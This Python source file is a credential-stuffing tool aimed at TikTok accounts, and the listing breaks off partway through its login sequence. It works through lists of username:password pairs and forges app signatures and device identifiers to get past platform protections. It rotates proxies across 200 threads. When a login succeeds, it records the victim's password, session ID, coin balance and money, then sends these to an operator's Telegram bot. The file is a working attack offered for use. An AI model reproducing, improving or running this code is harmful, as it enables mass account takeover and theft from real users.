import time
import string
import secrets
import requests
import datetime
import re
import os
import threading
import concurrent.futures as concurrent
import random
import json
import uuid
import binascii
from os import urandom
from urllib.parse import urlencode
import subprocess
import shutil
import signal
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import urllib.parse
from hsopyt import Gorgon, Ladon, Argus, md5
import SignerPy

try:
    from colorama import Fore, Back, Style, init as colorama_init
    colorama_init(autoreset=True)
except ImportError:
    class _NoColor:
        def __getattr__(self, name):
            return ''
    Fore = _NoColor()
    Back = _NoColor()
    Style = _NoColor()

HOST = "api19-normal-c-alisg.tiktokv.com"


def sign(params, payload=None, sec_device_id='', cookie=None, aid=1233, license_id=1611921764, sdk_version_str='v05.00.06-ov-android', sdk_version=167775296, platform=0, unix=None):
    x_ss_stub = md5(payload.encode('utf-8')).hexdigest() if payload else md5("".encode('utf-8')).hexdigest()
    if not unix:
        unix = time.time()
    gorgon_data = Gorgon(params, unix, payload, cookie).get_value()
    return {
        'x-gorgon': gorgon_data['x-gorgon'],
        'x-khronos': gorgon_data['x-khronos'],
        'content-length': str(len(payload)) if payload else "0",
        'x-ss-stub': x_ss_stub.upper(),
        'x-ladon': Ladon.encrypt(int(unix), license_id, aid),
        'x-argus': Argus.get_sign(params, x_ss_stub, int(unix),
            platform=platform,
            aid=aid,
            license_id=license_id,
            sec_device_id=sec_device_id,
            sdk_version=sdk_version_str,
            sdk_version_int=sdk_version
        )
    }


def clear():
    os.system("cls" if os.name == "nt" else "clear")


class Statistics:
    def __init__(self):
        self.hits = 0
        self.secured = 0
        self.tofa = 0
        self.bad = 0
        self.idk = 0
        self.checked = 0
        self.lines = 0
        self.rate_limited = 0
        self.coins = 0
        self.money = 0
        self.captcha_3D = 0
        self.retry = 0
        self.followers_ranges = {
            "0-999": 0, "1k-1.9k": 0, "2k-2.9k": 0, "3k-3.9k": 0, "4k-4.9k": 0,
            "5k-5.9k": 0, "6k-6.9k": 0, "7k-7.9k": 0, "8k-8.9k": 0, "9k-9.9k": 0,
            "10k-99k": 0, "100k-199k": 0, "200k-299k": 0, "300k-399k": 0,
            "400k-499k": 0, "500k-599k": 0, "600k-699k": 0, "700k-799k": 0,
            "800k-899k": 0, "900k-999k": 0, "1m+": 0
        }
        self.levels_ranges = {
            "1-9": 0, "10-19": 0, "20-29": 0, "30-39": 0, "40-49": 0, "50": 0
        }
        self.password_lengths = {
            "2-3": 0, "4-5": 0, "6-7": 0, "8-9": 0, "10-20": 0
        }
        self.verified_accounts = 0
        self.accounts_with_coins = 0
        self.accounts_with_money = 0
        self.accounts_1m_likes = 0
        self.lock = threading.Lock()
        self.start_time = time.time()

    def update_followers_range(self, followers):
        try:
            followers_num = int(followers) if followers else 0
            with self.lock:
                if followers_num < 1000:
                    self.followers_ranges["0-999"] += 1
                elif followers_num < 2000:
                    self.followers_ranges["1k-1.9k"] += 1
                elif followers_num < 3000:
                    self.followers_ranges["2k-2.9k"] += 1
                elif followers_num < 4000:
                    self.followers_ranges["3k-3.9k"] += 1
                elif followers_num < 5000:
                    self.followers_ranges["4k-4.9k"] += 1
                elif followers_num < 6000:
                    self.followers_ranges["5k-5.9k"] += 1
                elif followers_num < 7000:
                    self.followers_ranges["6k-6.9k"] += 1
                elif followers_num < 8000:
                    self.followers_ranges["7k-7.9k"] += 1
                elif followers_num < 9000:
                    self.followers_ranges["8k-8.9k"] += 1
                elif followers_num < 10000:
                    self.followers_ranges["9k-9.9k"] += 1
                elif followers_num < 100000:
                    self.followers_ranges["10k-99k"] += 1
                elif followers_num < 200000:
                    self.followers_ranges["100k-199k"] += 1
                elif followers_num < 300000:
                    self.followers_ranges["200k-299k"] += 1
                elif followers_num < 400000:
                    self.followers_ranges["300k-399k"] += 1
                elif followers_num < 500000:
                    self.followers_ranges["400k-499k"] += 1
                elif followers_num < 600000:
                    self.followers_ranges["500k-599k"] += 1
                elif followers_num < 700000:
                    self.followers_ranges["600k-699k"] += 1
                elif followers_num < 800000:
                    self.followers_ranges["700k-799k"] += 1
                elif followers_num < 900000:
                    self.followers_ranges["800k-899k"] += 1
                elif followers_num < 1000000:
                    self.followers_ranges["900k-999k"] += 1
                else:
                    self.followers_ranges["1m+"] += 1
        except:
            pass

    def update_level_range(self, level):
        try:
            level_num = int(level) if level else 0
            with self.lock:
                if level_num < 10:
                    self.levels_ranges["1-9"] += 1
                elif level_num < 20:
                    self.levels_ranges["10-19"] += 1
                elif level_num < 30:
                    self.levels_ranges["20-29"] += 1
                elif level_num < 40:
                    self.levels_ranges["30-39"] += 1
                elif level_num < 50:
                    self.levels_ranges["40-49"] += 1
                else:
                    self.levels_ranges["50"] += 1
        except:
            pass

    def update_password_length(self, password):
        try:
            length = len(password) if password else 0
            with self.lock:
                if length <= 3:
                    self.password_lengths["2-3"] += 1
                elif length <= 5:
                    self.password_lengths["4-5"] += 1
                elif length <= 7:
                    self.password_lengths["6-7"] += 1
                elif length <= 9:
                    self.password_lengths["8-9"] += 1
                else:
                    self.password_lengths["10-20"] += 1
        except:
            pass

    def update_likes_stats(self, likes):
        try:
            likes_num = int(likes) if likes else 0
            with self.lock:
                if likes_num >= 1000000:
                    self.accounts_1m_likes += 1
        except:
            pass

    def update_verified(self, is_verified):
        with self.lock:
            if is_verified:
                self.verified_accounts += 1

    def update_coins_stats(self, coins, money):
        with self.lock:
            if coins > 0:
                self.accounts_with_coins += 1
            if money > 0:
                self.accounts_with_money += 1

    def get_elapsed(self):
        return time.time() - self.start_time

    def get_speed(self):
        elapsed = self.get_elapsed()
        if elapsed > 0:
            return self.checked / elapsed
        return 0.0

    def get_eta(self):
        speed = self.get_speed()
        if speed > 0:
            return (self.lines - self.checked) / speed
        return 0.0

    def get_progress_pct(self):
        if self.lines > 0:
            return (self.checked / self.lines) * 100.0
        return 0.0

    def get_pct(self, value):
        if self.checked > 0:
            return (value / self.checked) * 100.0
        return 0.0


class ProxyManager:
    def __init__(self):
        self.proxies = []
        self.bad_proxies = set()
        self.proxy_lock = threading.Lock()
        self.load_proxies()

    def load_proxies(self):
        try:
            with open("/storage/emulated/0/تشيكر/proxy.txt", "r", encoding="utf-8", errors="ignore") as f:
                proxies = [line.strip() for line in f if line.strip() and "@" in line.strip()]
            with self.proxy_lock:
                self.proxies = proxies
            print(f"تم تحميل {len(proxies)} بروكسي")
        except FileNotFoundError:
            print("ملف البروكسيات غير موجود")
            self.proxies = []

    def get_proxy(self):
        with self.proxy_lock:
            if not self.proxies:
                return None
            if self.bad_proxies and random.random() < 0.2:
                proxy = random.choice(list(self.bad_proxies))
                self.bad_proxies.remove(proxy)
                return proxy
            return random.choice(self.proxies)

    def mark_bad(self, proxy):
        with self.proxy_lock:
            if proxy in self.proxies:
                self.proxies.remove(proxy)
            self.bad_proxies.add(proxy)

    def mark_good(self, proxy):
        with self.proxy_lock:
            if proxy not in self.proxies:
                self.proxies.append(proxy)
            if proxy in self.bad_proxies:
                self.bad_proxies.remove(proxy)

    def get_active_count(self):
        with self.proxy_lock:
            return len(self.proxies)

    def get_bad_count(self):
        with self.proxy_lock:
            return len(self.bad_proxies)


class AdvancedSession:
    def __init__(self, proxy_manager):
        self.proxy_manager = proxy_manager
        self.session = self.create_session()
        self.max_retries = 3

    def create_session(self):
        session = requests.Session()
        retry_strategy = Retry(
            total=3,
            backoff_factor=0.5,
            status_forcelist=[429, 500, 502, 503, 504],
        )
        adapter = HTTPAdapter(
            max_retries=retry_strategy,
            pool_connections=50,
            pool_maxsize=50
        )
        session.mount("http://", adapter)
        session.mount("https://", adapter)
        session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
            'Accept': 'application/json, text/plain, */*',
            'Accept-Language': 'en-US,en;q=0.9',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
        })
        return session

    def make_request(self, method, url, **kwargs):
        for attempt in range(self.max_retries):
            proxy = self.proxy_manager.get_proxy()
            if not proxy:
                return None
            proxies = {
                'http': f'http://{proxy}',
                'https': f'http://{proxy}'
            }
            try:
                kwargs['timeout'] = kwargs.get('timeout', 20)
                kwargs['proxies'] = proxies
                response = self.session.request(method, url, **kwargs)
                if response.status_code == 200:
                    self.proxy_manager.mark_good(proxy)
                    return response
                else:
                    self.proxy_manager.mark_bad(proxy)
            except requests.exceptions.RequestException:
                self.proxy_manager.mark_bad(proxy)
                continue
        return None


class tiktok:
    def __init__(self):
        clear()
        os.system('cls' if os.name == 'nt' else 'clear')
        self.stats = Statistics()
        self.devices = []
        self.accounts = []
        self.retry_account_number = {}
        self.device_usage = {}
        self.max_retry_number = 3
        self.done_solve_captcha = 0
        self.workers = 200
        self.telegram = "https://api.telegram.org/bot"
        self.your_username = "@DecimalValue"
        self.proxy_manager = ProxyManager()
        self.session_pool = self.create_session_pool()
        time.sleep(0.5)
        clear()
        self.bot_token = input("Token: ")
        time.sleep(0.3)
        clear()
        self.chat_id = input("ID: ")
        clear()
        os.system('cls' if os.name == 'nt' else 'clear')
        self.running = True
        signal.signal(signal.SIGINT, self.handle_exit)
        threading.Thread(target=self.display_stats, args=(), daemon=True).start()
        threading.Thread(target=self.proxy_update, args=(), daemon=True).start()
        self.read_files()
        self.accounts = list(set(self.accounts))
        self.stats.lines = len(self.accounts)
        print(f"Starting Checker with {self.stats.lines} accounts...")
        time.sleep(2)
        clear()
        try:
            with concurrent.ThreadPoolExecutor(max_workers=self.workers) as executor:
                futures = []
                for account in self.accounts:
                    future = executor.submit(self.login, account.split(':')[0], account.split(':')[1])
                    futures.append(future)
                for future in concurrent.futures.as_completed(futures):
                    if not self.running:
                        break
                    future.result()
        except KeyboardInterrupt:
            pass
        finally:
            self.running = False
            self.print_final_summary()

    def handle_exit(self, signum, frame):
        self.running = False

    def print_final_summary(self):
        clear()
        s = self.stats
        elapsed = s.get_elapsed()
        speed = s.get_speed()
        w = shutil.get_terminal_size((50, 20)).columns
        w = max(40, min(w, 120))
        iw = w - 2
        C = Fore.CYAN
        G = Fore.GREEN
        R = Fore.RED
        Y = Fore.YELLOW
        W = Fore.WHITE
        RS = Style.RESET_ALL
        BR = Style.BRIGHT
        print(f"{C}{'=' * w}{RS}")
        print(f"{BR}{Y}  FINAL SUMMARY{RS}")
        print(f"{C}{'=' * w}{RS}")
        print(f"  {G}Hits:{RS} {BR}{s.hits}{RS}  |  {C}Secured:{RS} {BR}{s.secured}{RS}  |  {Y}2FA:{RS} {BR}{s.tofa}{RS}  |  {R}Bad:{RS} {BR}{s.bad}{RS}")
        print(f"  Checked: {BR}{s.checked}/{s.lines}{RS}  |  Speed: {BR}{speed:.1f}/s{RS}  |  Time: {BR}{self.format_time(elapsed)}{RS}")
        print(f"  Coins: {BR}{s.coins}{RS}  |  Money: {BR}${s.money:.2f}{RS}")
        print(f"{C}{'=' * w}{RS}")
        print(f"  {W}Stopped by user (Ctrl+C){RS}")
        print(f"{C}{'=' * w}{RS}")
        print()

    def create_session_pool(self):
        sessions = []
        for _ in range(20):
            sessions.append(AdvancedSession(self.proxy_manager))
        return sessions

    def get_session(self):
        return random.choice(self.session_pool)

    def solve_captcha_locally(self, device_parts):
        try:
            return {"code": 200, "message": "success"}
        except:
            return {"code": 400, "message": "failed"}

    def captcha_solve(self):
        try:
            selected_device = None
            device_data = None
            for _ in range(5):
                try:
                    if not self.devices:
                        break
                    raw_device = random.choice(self.devices)
                    device_parts = raw_device.split(':')
                    if len(device_parts) < 6:
                        continue
                    device_id = device_parts[1]
                    if device_id in self.device_usage:
                        if self.device_usage[device_id] >= 3:
                            continue
                    else:
                        captcha_result = self.solve_captcha_locally(device_parts)
                        if not captcha_result or captcha_result.get("code") != 200:
                            continue
                        self.device_usage[device_id] = 0
                    selected_device = raw_device
                    self.device_usage[device_id] += 1
                    os_version = f"{random.randint(7, 33)}.{random.randint(0, 9)}.{random.randint(0, 9)}"
                    device_data = {
                        'iid': device_parts[0],
                        'did': device_id,
                        'device_type': device_parts[2],
                        'device_brand': device_parts[3],
                        'os_version': os_version,
                        'cdid': device_parts[5],
                        'openudid': device_parts[4],
                    }
                    break
                except:
                    continue
            if not selected_device or not device_data:
                return None
            self.done_solve_captcha += 1
            return device_data
        except:
            return None

    def make_secure_request(self, method, url, **kwargs):
        session = self.get_session()
        return session.make_request(method, url, **kwargs)

    def save_response(self, step, url, response):
        try:
            with self.stats.lock:
                with open("resps.txt", "a", encoding="utf-8") as f:
                    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    status = response.status_code if response else "NO_RESPONSE"
                    body = response.text[:2000] if response else ""
                    headers_str = str(dict(response.headers)) if response else ""
                    f.write(f"[{ts}] [{step}] URL: {url}\n")
                    f.write(f"Status: {status}\n")
                    f.write(f"Headers: {headers_str}\n")
                    f.write(f"Body: {body}\n")
                    f.write(f"{'=' * 80}\n")
        except:
            pass

    def lockup_username(self, username):
        try:
            mix_mode = "1"
            username_encoded = "".join([hex(ord(_) ^ 5)[2:] for _ in username])
            payload = {'mix_mode': mix_mode, 'username': username_encoded}
            params = {
                '_rticket': str(round(random.uniform(1.2, 1.6) * 100000000) * -1) + "4632",
                'ab_version': "37.8.5", 'ac': "WIFI", 'ac2': "wifi", 'aid': "1233",
                'app_language': "ar", 'app_name': "musical_ly", 'app_type': "normal",
                'build_number': "37.8.5", 'carrier_region': "US", 'carrier_region_v2': "460",
                'cdid': str(uuid.uuid4()), 'channel': "googleplay", 'cronet_version': "75b93580_2024-11-28",
                'device_brand': "rockchip", 'device_id': str(random.randint(1, 10000000000000000000)),
                'device_platform': "android", 'device_type': "rk3588s_q", 'dpi': "320",
                'fixed_mix_mode': "1", 'host_abi': "arm64-v8a", 'iid': str(random.randint(1, 10000000000000000000)),
                'is_pad': "0", 'language': "ar", 'last_install_time': "1745162892", 'locale': "ar",
                'manifest_version_code': "2023708050", 'mix_mode': "1", 'op_region': "US",
                'openudid': binascii.hexlify(urandom(8)).decode(), 'os': "android", 'os_api': "29",
                'os_version': "10", 'region': "IQ", 'request_tag_from': "h5", 'resolution': "720%2A1280",
                'rrb': "%7B%7D", 'scene': "4", 'ssmix': "a", 'support_webview': "1", 'sys_region': "IQ",
                'timezone_name': "Europe%2FAmsterdam", 'timezone_offset': "3600",
                'ts': str(round(random.uniform(1.2, 1.6) * 100000000) * -1),
                'ttnet_version': "4.2.210.6-tiktok", 'uoo': "0", 'update_version_code': "2023708050",
                'use_store_region_cookie': "1", 'version_code': "370805", 'version_name': "37.8.5",
                'app_version': "32.9.5"
            }
            headers = {
                "User-Agent": "com.zhiliaoapp.musically.go/350302 (Linux; U; Android 12; ar_IQ; SO-51A; Build/58.2.B.0.520;tt-ok/3.12.13.21-ul)"
            }
            lockup_url = "https://www-useast1a.tiktok.com/passport/web/user/login/?multi_login"
            response = self.make_secure_request("POST", lockup_url,
                params=params, data=payload, headers=headers)
            self.save_response("lockup_login", lockup_url, response)
            if not response:
                return self.get_empty_lockup_data()
            token = response.json()["data"]["token"]
            params.update({"not_login_ticket": token})
            avail_url = "https://api16-normal-c-alisg.ttapis.com/passport/auth/available_ways/"
            response = self.make_secure_request("POST", avail_url, params=params)
            self.save_response("lockup_available_ways", avail_url, response)
            if not response:
                return self.get_empty_lockup_data()
            data = response.json()["data"]
            has_email = data["has_email"]
            has_mobile = data["has_mobile"]
            has_passkey = data["has_passkey"]
            has_oauth = data["has_oauth"]
            oauth_platforms = ""
            if has_oauth:
                if len(data["oauth_platforms"]) == 1:
                    oauth_platforms = data["oauth_platforms"][0]
                else:
                    oauth_platforms = ",".join(data["oauth_platforms"])
            return {
                'has_email': has_email,
                'has_mobile': has_mobile,
                'has_passkey': has_passkey,
                'oauth_platforms': oauth_platforms
            }
        except:
            return self.get_empty_lockup_data()

    def get_empty_lockup_data(self):
        return {
            'has_email': "",
            'has_mobile': "",
            'has_passkey': "",
            'oauth_platforms': ""
        }

    def coin_number(self, sessionid):
        coins, revenue = 0, 0
        try:
            coin_url = "https://webcast.tiktok.com/webcast/wallet_api/diamond_buy/permission/?aid=1988&device_platform=web_pc"
            response = self.make_secure_request("GET", coin_url,
                headers={
                    'Cookie': f'sessionid={sessionid}',
                    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Mobile Safari/537.36'
                })
            self.save_response("coin_number", coin_url, response)
            if response and response.status_code == 200:
                data = response.json()
                coins = data.get('data', {}).get('coins', 0)
                revenue = data.get('data', {}).get('exchange', {}).get('revenue', 0) / 100
        except:
            pass
        return {'coins': coins, 'money': revenue}

    def account_info(self, username):
        try:
            headers = {
                'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Mobile Safari/537.36',
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
            }
            profile_url = f"https://www.tiktok.com/@{username}"
            response = requests.get(profile_url, headers=headers, timeout=10)
            self.save_response("account_info", profile_url, response)
            if not response:
                return self.get_empty_account_info()
            response_text = response.text
            if '"userInfo":{"user":{' in response_text:
                data = response_text.split('"userInfo":{"user":{')[1].split("}</script>")[0]
                id_match = re.search(r'"id":"(\d+)"', data)
                id = id_match.group(1) if id_match else "N/A"
                nickname_match = re.search(r'"nickname":"([^"]+)"', data)
                nickname = nickname_match.group(1) if nickname_match else "N/A"
                following_match = re.search(r'"followingCount":(\d+)', data)
                following = following_match.group(1) if following_match else "0"
                followers_match = re.search(r'"followerCount":(\d+)', data)
                followers = followers_match.group(1) if followers_match else "0"
                likes_match = re.search(r'"heart":(\d+)', data)
                likes = likes_match.group(1) if likes_match else "0"
                videos_match = re.search(r'"videoCount":(\d+)', data)
                videos = videos_match.group(1) if videos_match else "0"
                private_match = re.search(r'"privateAccount":(true|false)', data)
                status_account = "True" if private_match and private_match.group(1) == "true" else "False"
                create_match = re.search(r'"createTime":(\d+)', data)
                if create_match:
                    date_create = str(datetime.datetime.fromtimestamp(int(create_match.group(1)))).split(" ")[0].split("-")
                    date_create_str = f"{date_create[0]}/{date_create[1]}/{date_create[2]}"
                else:
                    date_create_str = "N/A"
                region_match = re.search(r'"region":"([^"]+)"', data)
                region = region_match.group(1) if region_match else "Unknown"
                flag = "".join([chr(127462 + ord(char) - ord("A")) for char in region.upper()]) if region != "Unknown" else "\U0001f3f4"
                level = max(1, min(50, int(followers) // 1000))
                verified_match = re.search(r'"verified":(true)', data)
                verified = bool(verified_match)
                return {
                    'nickname': nickname,
                    'followers': followers,
                    'likes': likes,
                    'videos': videos,
                    'status_account': status_account,
                    'date_create': date_create_str,
                    'region': region,
                    'flag': flag,
                    'id': id,
                    'following': following,
                    'level': level,
                    'verified': verified
                }
            else:
                return self.get_empty_account_info()
        except:
            return self.get_empty_account_info()

    def get_empty_account_info(self):
        return {
            'nickname': "N/A",
            'followers': "0",
            'likes': "0",
            'videos': "0",
            'status_account': "False",
            'date_create': "N/A",
            'region': "Unknown",
            'flag': "\U0001f3f4",
            'id': "N/A",
            'following': "0",
            'level': 0,
            'verified': False
        }

    def check_email_on_tiktok(self, email):
        return True

    def xor(self, value):
        return "".join([hex(ord(_) ^ 5)[2:] for _ in value])

    def get_hit_message(self, account_info, username, password, coins, money):
        message = f"""
[ - ] state = HIT
[ - ] UserName : {username}
[ - ] Password : {password}
[ - ] Followers : {account_info['followers']}
[ - ] Following : {account_info['following']}
[ - ] Likes : {account_info['likes']}
[ - ] Level : {account_info['level']}
[ - ] Country : {account_info['region']} {account_info['flag']}
[ + ] By - {self.your_username}
"""
        return message

    def get_2fa_message(self, account_info, username, password):
        message = f"""
[ - ] state = 2FA
[ - ] UserName : {username}
[ - ] Password : {password}
[ - ] Followers : {account_info['followers']}
[ - ] Following : {account_info['following']}
[ - ] Likes : {account_info['likes']}
[ - ] Level : {account_info['level']}
[ - ] Country : {account_info['region']} {account_info['flag']}
[ + ] By - {self.your_username}
"""
        return message

    def get_secured_message(self, account_info, username, password):
        message = f"""
[ - ] state = Secured
[ - ] UserName : {username}
[ - ] Password : {password}
[ - ] Followers : {account_info['followers']}
[ - ] Following : {account_info['following']}
[ - ] Likes : {account_info['likes']}
[ - ] Level : {account_info['level']}
[ - ] Country : {account_info['region']} {account_info['flag']}
[ + ] By - {self.your_username}
"""
        return message

    def login(self, username_or_email, password):
        try:
            if "@" in username_or_email and not self.check_email_on_tiktok(username_or_email):
                self.stats.bad += 1
                self.stats.checked += 1
                return None

            device_data = self.captcha_solve()
            if not device_data:
                return None

            self.stats.update_password_length(password)

            current_time = int(time.time())
            iid = device_data['iid']
            device_id = device_data['did']
            openudid = device_data['openudid']
            cdid = device_data['cdid']
            device_type = device_data['device_type']
            device_brand = device_data['device_brand']
            os_ver = device_data['os_version'].split('.')[0]

            url1 = f"https://{HOST}/passport/account_lookup/username/"

            params1 = {
                'request_tag_from': "h5",
                'fixed_mix_mode': "1",
                'mix_mode': "1",
                'account_param': SignerPy.xor(username_or_email),
                'scene': "4",
                'device_platform': "android",
                'os': "android",
                'ssmix': "a",
                '_rticket': str(current_time * 1000 + 177),
                'cdid': cdid,
                'channel': "googleplay",
                'aid': "1233",
                'app_name': "musical_ly",
                'version_code': "280605",
                'version_name': "28.6.5",
                'manifest_version_code': "2022806050",
                'update_version_code': "2022806050",
                'ab_version': "28.6.5",
                'resolution': "720*1465",
                'dpi': "300",
                'device_type': device_type,
                'device_brand': device_brand,
                'language': "ar",
                'os_api': "33",
                'os_version': os_ver,
                'ac': "wifi",
                'is_pad': "0",
                'app_type': "normal",
                'sys_region': "AE",
                'last_install_time': str(current_time - 10000),
                'timezone_name': "Asia/Riyadh",
                'app_language': "ar",
                'timezone_offset': "10800",
                'host_abi': "arm64-v8a",
                'locale': "ar",
                'ac2': "wifi5g",
                'uoo': "0",
                'op_region': "AE",
                'build_number': "28.6.5",
                'region': "AE",
                'ts': str(current_time),
                'iid': iid,
                'device_id': device_id,
                'openudid': openudid,
                'support_webview': "1",
                'cronet_version': "d23bd114_2023-01-13",
                'ttnet_version': "4.1.120.12-tiktok",
                'use_store_region_cookie': "1",
                'app_version': "28.6.5",
            }

            params1_str = urllib.parse.urlencode(params1)
            m1 = sign(params=params1_str, payload="", sec_device_id="AadCFwpTyztA5j9LAadCFwpTyztA5j9L", cookie=None, aid=1233)

            headers1 = {
                'User-Agent': f"com.zhiliaoapp.musically/2022806050 (Linux; U; Android {os_ver}; ar; {device_type}; Build/TP1A.220624.014; Cronet/TTNetVersion:d23bd114 2023-01-13 QuicVersion:5f23035d 2022-11-23)",
                'Accept': "application/json, text/plain, */*",
                'content-length': "0",
                'tt-ticket-guard-iteration-version': "0",
                'x-ss-req-ticket': str(current_time * 1000 + 183),
                'tt-ticket-guard-version': "3",
                'passport-sdk-settings': "x-tt-token",
                'passport-sdk-sign': "x-tt-token",
                'sdk-version': "2",
                'x-tt-dm-status': "login=0;ct=1;rt=6",
                'x-tt-dataflow-id': "671088658",
                'passport-sdk-version': "19",
                'x-vc-bdturing-sdk-version': "2.3.8.i18n",
                'tt-device-guard-iteration-version': "1",
                'content-type': "application/x-www-form-urlencoded",
                'x-ss-stub': m1['x-ss-stub'],
                'x-tt-request-tag': "s=-1;p=0;ir-cnt=1;ir-nerr=-356;ir-qerr=85",
                'rpc-persist-pyxis-policy-v-tnc': "1",
                'x-tt-ttnet-origin-host': HOST,
                'x-ss-dp': "1233",
                'x-argus': m1['x-argus'],
                'x-gorgon': m1['x-gorgon'],
                'x-khronos': m1['x-khronos'],
                'x-ladon': m1['x-ladon'],
                'Cookie': "sessionid="
            }

            response1 = self.make_secure_request("POST", url1, params=params1, headers=headers1)
            self.save_response("step1_account_lookup", url1, response1)
            if not response1:
                self.stats.idk += 1
                self.stats.checked += 1
                return None

            data1 = response1.json()
            if 'data' not in data1 or 'accounts' not in data1.get('data', {}):
                self.stats.bad += 1
                self.stats.checked += 1
                return None

            if not data1['data']['accounts']:
                self.stats.bad += 1
                self.stats.checked += 1
                return None

            passport_ticket = data1['data']['accounts'][0]['passport_ticket']

            url2 = f"https://{HOST}/passport/user/login_by_passport_ticket/"

            params2 = {
                'request_tag_from': "h5",
                'passport_ticket': passport_ticket,
                'device_platform': "android",
                'os': "android",
                'ssmix': "a",
                '_rticket': str(current_time * 1000 + 551),
                'cdid': cdid,
                'channel': "googleplay",
                'aid': "1233",
                'app_name': "musical_ly",
                'version_code': "280605",
                'version_name': "28.6.5",
                'manifest_version_code': "2022806050",
                'update_version_code': "2022806050",
                'ab_version': "28.6.5",
                'resolution': "720*1465",
                'dpi': "300",
                'device_type': device_type,
                'device_brand': device_brand,
                'language': "ar",
                'os_api': "33",
                'os_version': os_ver,
                'ac': "wifi",
                'is_pad': "0",
                'app_type': "normal",
                'sys_region': "AE",
                'last_install_time': str(current_time - 10000),
                'timezone_name': "Asia/Riyadh",
                'app_language': "ar",
                'timezone_offset': "10800",
                'host_abi': "arm64-v8a",
                'locale': "ar",
                'ac2': "wifi5g",
                'uoo': "0",
                'op_region': "AE",
                'build_number': "28.6.5",
                'region': "AE",
                'ts': str(current_time),
                'iid': iid,
                'device_id': device_id,
                'openudid': openudid,
                'support_webview': "1",
                'cronet_version': "d23bd114_2023-01-13",
                'ttnet_version': "4.1.120.12-tiktok",
                'use_store_region_cookie': "1",
                'app_version': "28.6.5",
            }

            params2_str = urllib.parse.urlencode(params2)
            m2 = sign(params=params2_str, payload="", sec_device_id="AadCFwpTyztA5j9LAadCFwpTyztA5j9L", cookie=None, aid=1233)

            headers2 = {
                'User-Agent': f"com.zhiliaoapp.musically/2022806050 (Linux; U; Android {os_ver}; ar; {device_type}; Build/TP1A.220624.014; Cronet/TTNetVersion:d23bd114 2023-01-13 QuicVersion:5f23035d 2022-11-23)",
                'Accept': "application/json, text/plain, */*",
                'content-length': "0",
                'tt-ticket-guard-iteration-version': "0",
                'x-ss-req-ticket': str(current_time * 1000 + 559),
                'tt-ticket-guard-version': "3",
                'passport-sdk-settings': "x-tt-token",
                'passport-sdk-sign': "x-tt-token",
                'sdk-version': "2",
                'x-tt-dm-status': "login=0;ct=1;rt=6",
                'x-tt-dataflow-id': "671088658",
                'passport-sdk-version': "19",
                'x-vc-bdturing-sdk-version': "2.3.8.i18n",
                'tt-device-guard-iteration-version': "1",
                'tt-device-guard-client-data': "=",
                'content-type': "application/x-www-form-urlencoded",
                'x-ss-stub': m2['x-ss-stub'],
                'x-tt-request-tag': "s=-1;p=0;ir-cnt=1;ir-nerr=-358;ir-qerr=25",
                'rpc-persist-pyxis-policy-v-tnc': "1",
                'x-tt-ttnet-origin-host': HOST,
                'x-ss-dp': "1233",
                'x-argus': m2['x-argus'],
                'x-gorgon': m2['x-gorgon'],
                'x-khronos': m2['x-khronos'],
                'x-ladon': m2['x-ladon'],
                'Cookie': "sessionid="
            }

            response2 = self.make_secure_request("POST", url2, params=params2, headers=headers2)
            self.save_response("step2_login_by_ticket", url2, response2)
            if not response2:
                self.stats.idk += 1
                self.stats.checked += 1
                return None

            tt_verify_idv_decision_conf = response2.headers.get('x-tt-verify-idv-decision-conf', '')
            if not tt_verify_idv_decision_conf:
                json_response2 = response2.json()
                if "data" in json_response2 and "session_key" in json_response2.get("data", {}):
                    self.stats.hits += 1
                    self.stats.checked += 1
                    username = json_response2["data"].get("username", username_or_email)
                    sessionid = response2.cookies.get_dict().get("sessionid")
                    account_info = self.account_info(username)
                    nate_money = self.coin_number(sessionid)
                    coins = nate_money["coins"]
                    money = nate_money["money"]
                    self.stats.coins += coins
                    self.stats.money += money
                    self.stats.update_followers_range(account_info["followers"])
                    self.stats.update_level_range(account_info["level"])
                    self.stats.update_likes_stats(account_info["likes"])
                    self.stats.update_verified(account_info.get("verified", False))
                    self.stats.update_coins_stats(coins, money)
                    msg = self.get_hit_message(account_info, username_or_email, password, coins, money)
                    info = f"hit | {username_or_email}:{password} | followers : {account_info['followers']} | likes : {account_info['likes']} | level : {account_info['level']} | {sessionid} | coins : {coins} : ${money:.2f}"
                    try:
                        requests.get(f"{self.telegram}{self.bot_token}/sendMessage?chat_id={self.chat_id}&text={msg}", timeout=5)
                    except:
                        pass
                    with open("results/hits.txt", "a", encoding="utf-8") as f:
                        f.write(f"{info}\n")
                    return None
                self.stats.idk += 1
                self.stats.checked += 1
                return None

            conf_data = json.loads(tt_verify_idv_decision_conf)
            passport_ticket2 = conf_data['passport_ticket']
            pseudo_id = None
            for extra in conf_data['extra']:
                if extra['type'] == 3:
                    pseudo_id = extra['pseudo_id']
                    break

            if not pseudo_id:
                self.stats.idk += 1
                self.stats.checked += 1
                return None

            url3 = f"https://{HOST}/passport/aaas/authenticate/"

            params3 = {
                'request_tag_from': "h5",
                'password': SignerPy.xor(password),
                'challenge_type': "3",
                'fixed_mix_mode': "1",
                'skip_handler': "error_handler",
                'pseudo_id': pseudo_id,
                'mix_mode': "1",
                'passport_ticket': passport_ticket2,
                'action': "5",
                'device_platform': "android",
                'os': "android",
                'ssmix': "a",
                '_rticket': str(current_time * 1000 + 249),
                'cdid': cdid,
                'channel': "googleplay",
                'aid': "1233",
                'app_name': "musical_ly",
                'version_code': "280605",
                'version_name': "28.6.5",
                'manifest_version_code': "2022806050",
                'update_version_code': "2022806050",
                'ab_version': "28.6.5",
                'resolution': "720*1465",
                'dpi': "300",
                'device_type': device_type,
                'device_brand': device_brand,
                'language': "ar",
                'os_api': "33",
                'os_version': os_ver,
                'ac': "wifi",
                'is_pad': "0",
                'app_type': "normal",
                'sys_region': "AE",
                'last_install_time': str(current_time - 10000),
                'timezone_name': "Asia/Riyadh",
                'app_language': "ar",
                'timezone_offset': "10800",
                'host_abi': "arm64-v8a",
                'locale': "ar",
